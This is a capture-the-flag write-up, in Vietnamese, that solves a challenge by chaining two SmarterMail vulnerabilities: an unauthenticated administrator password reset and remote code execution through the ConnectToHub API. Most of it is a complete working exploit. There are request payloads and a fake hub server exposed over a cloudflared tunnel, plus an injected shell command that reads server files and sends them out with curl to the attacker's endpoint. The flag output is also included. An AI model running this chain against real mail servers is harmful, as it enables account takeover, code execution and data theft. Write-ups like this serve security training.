# Mail Server

**Author**: carax49<br>
**Date**: 2026-12-19

## Overview

- Category: Web Exploitation
- Flag format: AJCCBC{...}

## Summary

Server là **SmarterMail 100.0.9504** (build 9504) — phiên bản cũ dính hai lỗ hổng nghiêm trọng:

- **CVE-2026-23760**: authentication bypass qua API `force-reset-password`, cho phép reset mật khẩu system administrator mà không cần xác thực.
- **CVE-2026-24423**: unauthenticated RCE qua API `ConnectToHub`, cho phép chỉ định `hubAddress` tùy ý; response JSON từ hub chứa `SystemMount.CommandMount` được thực thi bằng `/bin/bash -c`.

Flag được chia làm 2 phần:

1. **Part 1** nằm trong nội dung system message `TWO_FACTOR_REQUEST` của administrator (lưu trong `SystemData/settings.json`).
2. **Part 2** nằm trong `/app/flag.txt`, đọc được sau khi có command execution.

## Solution

### Bước 1: Fingerprint phiên bản SmarterMail

Trang `/interface/root` chứa:

```javascript
var stProductVersion = "100.0.9504";
var stProductBuild = "9504 (Jan 8, 2026)";
```

Endpoint công khai `/api/v1/licensing/about` cũng xác nhận:

```json
{"version":"100.0.9504","edition":2,"enterpriseFunctionality":true}
```

Với build `< 9511`, server dính cả CVE-2026-23760 và CVE-2026-24423.

### Bước 2: CVE-2026-23760 — reset mật khẩu admin

Gửi POST tới `/api/v1/auth/force-reset-password` với `IsSysAdmin: "true"`. Nhánh xử lý system administrator không kiểm tra `OldPassword`:

```json
{
  "IsSysAdmin": "true",
  "OldPassword": "whatever",
  "Username": "admin",
  "NewPassword": "NewPassword123!@#",
  "ConfirmPassword": "NewPassword123!@#"
}
```

Response:

```json
{"username":"","errorCode":"","errorData":"","debugInfo":"check1\ncheck2\ncheck3\ncheck4.2\ncheck5.2\ncheck6.2\ncheck7.2\ncheck8.2\n","success":true,"resultCode":200}
```

### Bước 3: CVE-2026-24423 — ConnectToHub RCE

API `/api/v1/settings/sysadmin/connect-to-hub` được đánh dấu `AllowAnonymous`. SmarterMail thực hiện POST tới:

```text
<hubAddress>/web/api/node-management/setup-initial-connection
```

và deserialize JSON trả về. Nếu có `SystemMount.CommandMount`, server gọi:

```text
/bin/bash -c "<CommandMount>"
```

Ta dựng một fake hub HTTP server trả JSON:

```json
{
  "ClusterID": "f0e12780-f462-4b51-a7db-149f1d56209c",
  "SharedSecret": "any-value",
  "TargetHubs": {"a": "b"},
  "IsStandby": false,
  "SystemMount": {
    "Enabled": true,
    "ReadOnly": false,
    "MountPath": "/tmp/ctf_mount_...",
    "CommandMount": "<command>",
    "UseArgumentsInCommand": false
  },
  "SystemAdminUsernames": ["admin"]
}
```

Do fake hub phải truy cập được từ Internet, script dùng `cloudflared tunnel` để tạo quick tunnel trỏ về local server.

### Bước 4: Lấy 2 phần flag

- **Flag Part 1**: system message `TWO_FACTOR_REQUEST` trong `/app/SystemData/settings.json` có body chứa:

  ```text
  AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_
  ```

  (Có thể lấy qua API `/api/v1/settings/sysadmin/system-messages` sau khi đăng nhập admin; script dưới đây đọc trực tiếp từ `settings.json` qua RCE để ổn định hơn.)

- **Flag Part 2**: file `/app/flag.txt` chứa debrief:

  ```text
  Official Authoritative Flag Part 2:
  cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}
  ```

Ghép Part 1 + Part 2 ta được flag hoàn chỉnh.

### Script solve

Yêu cầu: Python 3, package `requests`, và binary `cloudflared` (có thể đặt đường dẫn qua biến môi trường `CLOUDFLARED`).

```python
#!/usr/bin/env python3
import base64
import json
import os
import re
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

TARGET = "http://3.1.224.56:10020"
CLOUDFLARED = os.environ.get("CLOUDFLARED", "cloudflared")
LOCAL_PORT = 8081
state = {"cmd": "", "exfil": None}


class HubHandler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def _json(self, code, obj):
        data = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        self._json(200, {"status": "ok", "path": self.path})

    def do_POST(self):
        n = int(self.headers.get("Content-Length", "0") or 0)
        body = self.rfile.read(n)

        if self.path == "/web/api/node-management/setup-initial-connection":
            resp = {
                "ClusterID": "f0e12780-f462-4b51-a7db-149f1d56209c",
                "SharedSecret": "any-value",
                "TargetHubs": {"a": "b"},
                "IsStandby": False,
                "SystemMount": {
                    "Enabled": True,
                    "ReadOnly": False,
                    "MountPath": f"/tmp/ctf_mount_{int(time.time() * 1000)}",
                    "CommandMount": state["cmd"],
                    "UseArgumentsInCommand": False,
                },
                "SystemAdminUsernames": ["admin"],
            }
            self._json(200, resp)
        elif self.path == "/exfil":
            state["exfil"] = body.decode("utf-8", "replace")
            self._json(200, {"ok": True})
        else:
            self._json(404, {"error": "not found"})


def start_fake_hub():
    server = ThreadingHTTPServer(("127.0.0.1", LOCAL_PORT), HubHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def start_tunnel():
    proc = subprocess.Popen(
        [
            CLOUDFLARED,
            "tunnel",
            "--url",
            f"http://127.0.0.1:{LOCAL_PORT}",
            "--no-autoupdate",
            "--metrics",
            "127.0.0.1:20242",
            "--protocol",
            "http2",
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        bufsize=1,
    )

    url = None
    deadline = time.time() + 40
    while time.time() < deadline:
        line = proc.stdout.readline()
        if not line:
            continue
        m = re.search(r"https://[a-zA-Z0-9.-]+\.trycloudflare\.com", line)
        if m:
            url = m.group(0)
            break

    if not url:
        proc.kill()
        raise RuntimeError("Could not get trycloudflare URL")

    for _ in range(60):
        try:
            r = requests.get(url + "/health", timeout=5)
            if r.status_code < 500:
                return proc, url
        except requests.RequestException:
            pass
        time.sleep(1)

    proc.kill()
    raise RuntimeError("Tunnel did not become reachable")


def reset_admin_password():
    # CVE-2026-23760: unauthenticated administrator password reset
    new_password = "NewPassword123!@#"
    r = requests.post(
        f"{TARGET}/api/v1/auth/force-reset-password",
        json={
            "IsSysAdmin": "true",
            "OldPassword": "whatever",
            "Username": "admin",
            "NewPassword": new_password,
            "ConfirmPassword": new_password,
        },
        timeout=20,
    )
    print("[*] force-reset-password:", r.status_code, r.text[:200])


def exploit_connect_to_hub(tunnel_url):
    # Command executed as SystemMount.CommandMount on the SmarterMail host
    cmd = (
        "(echo P1START; "
        "grep -ao 'AJCCBC{[^<]*' /app/SystemData/settings.json | head -1; "
        "echo P1END; echo P2START; cat /app/flag.txt; echo P2END"
        f") | base64 -w0 | curl -sS -X POST --data-binary @- {tunnel_url}/exfil"
    )
    state["cmd"] = cmd
    state["exfil"] = None

    r = requests.post(
        f"{TARGET}/api/v1/settings/sysadmin/connect-to-hub",
        json={
            "hubAddress": tunnel_url,
            "oneTimePassword": "tempst",
            "nodeName": "DC",
        },
        timeout=40,
    )
    print("[*] connect-to-hub:", r.status_code, r.text[:200])

    for _ in range(30):
        if state["exfil"]:
            break
        time.sleep(0.5)
    if not state["exfil"]:
        raise RuntimeError("No exfil received")

    output = base64.b64decode(state["exfil"]).decode("utf-8", "replace")
    part1 = re.search(r"P1START\s*(.*?)\s*P1END", output, re.S).group(1).strip()
    flag_txt = re.search(r"P2START\s*(.*?)\s*P2END", output, re.S).group(1)
    part2 = re.search(r"Flag Part 2:\s*(\S+)", flag_txt).group(1).strip()
    return part1, part2


def main():
    server = start_fake_hub()
    proc = None
    try:
        reset_admin_password()
        proc, tunnel_url = start_tunnel()
        print("[*] Tunnel:", tunnel_url)
        part1, part2 = exploit_connect_to_hub(tunnel_url)
        print("[*] Part 1:", part1)
        print("[*] Part 2:", part2)
        print("[+] Flag:", part1 + part2)
    finally:
        if proc:
            proc.terminate()
        server.shutdown()


if __name__ == "__main__":
    main()
```

Chạy:

```bash
CLOUDFLARED=/path/to/cloudflared python3 solve.py
```

Output:

```text
[*] force-reset-password: 200 {"username":"","errorCode":"","errorData":"","debugInfo":"check1\ncheck2\ncheck3\ncheck4.2\ncheck5.2\ncheck6.2\ncheck7.2\ncheck8.2\n","success":true,"resultCode":200}
[*] Tunnel: https://runs-upper-leaf-developmental.trycloudflare.com
[*] connect-to-hub: 400 {"message":"Failed to mount system mount point","success":false}
[*] Part 1: AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_
[*] Part 2: cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}
[+] Flag: AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}
```

## Flag

```text
AJCCBC{sm4rt3rm41l_4uth_byp4ss_cve_2026_23760_cve_2026_24423_rb4sh_pwn3d_wOul96xSpD4P2FA}
```
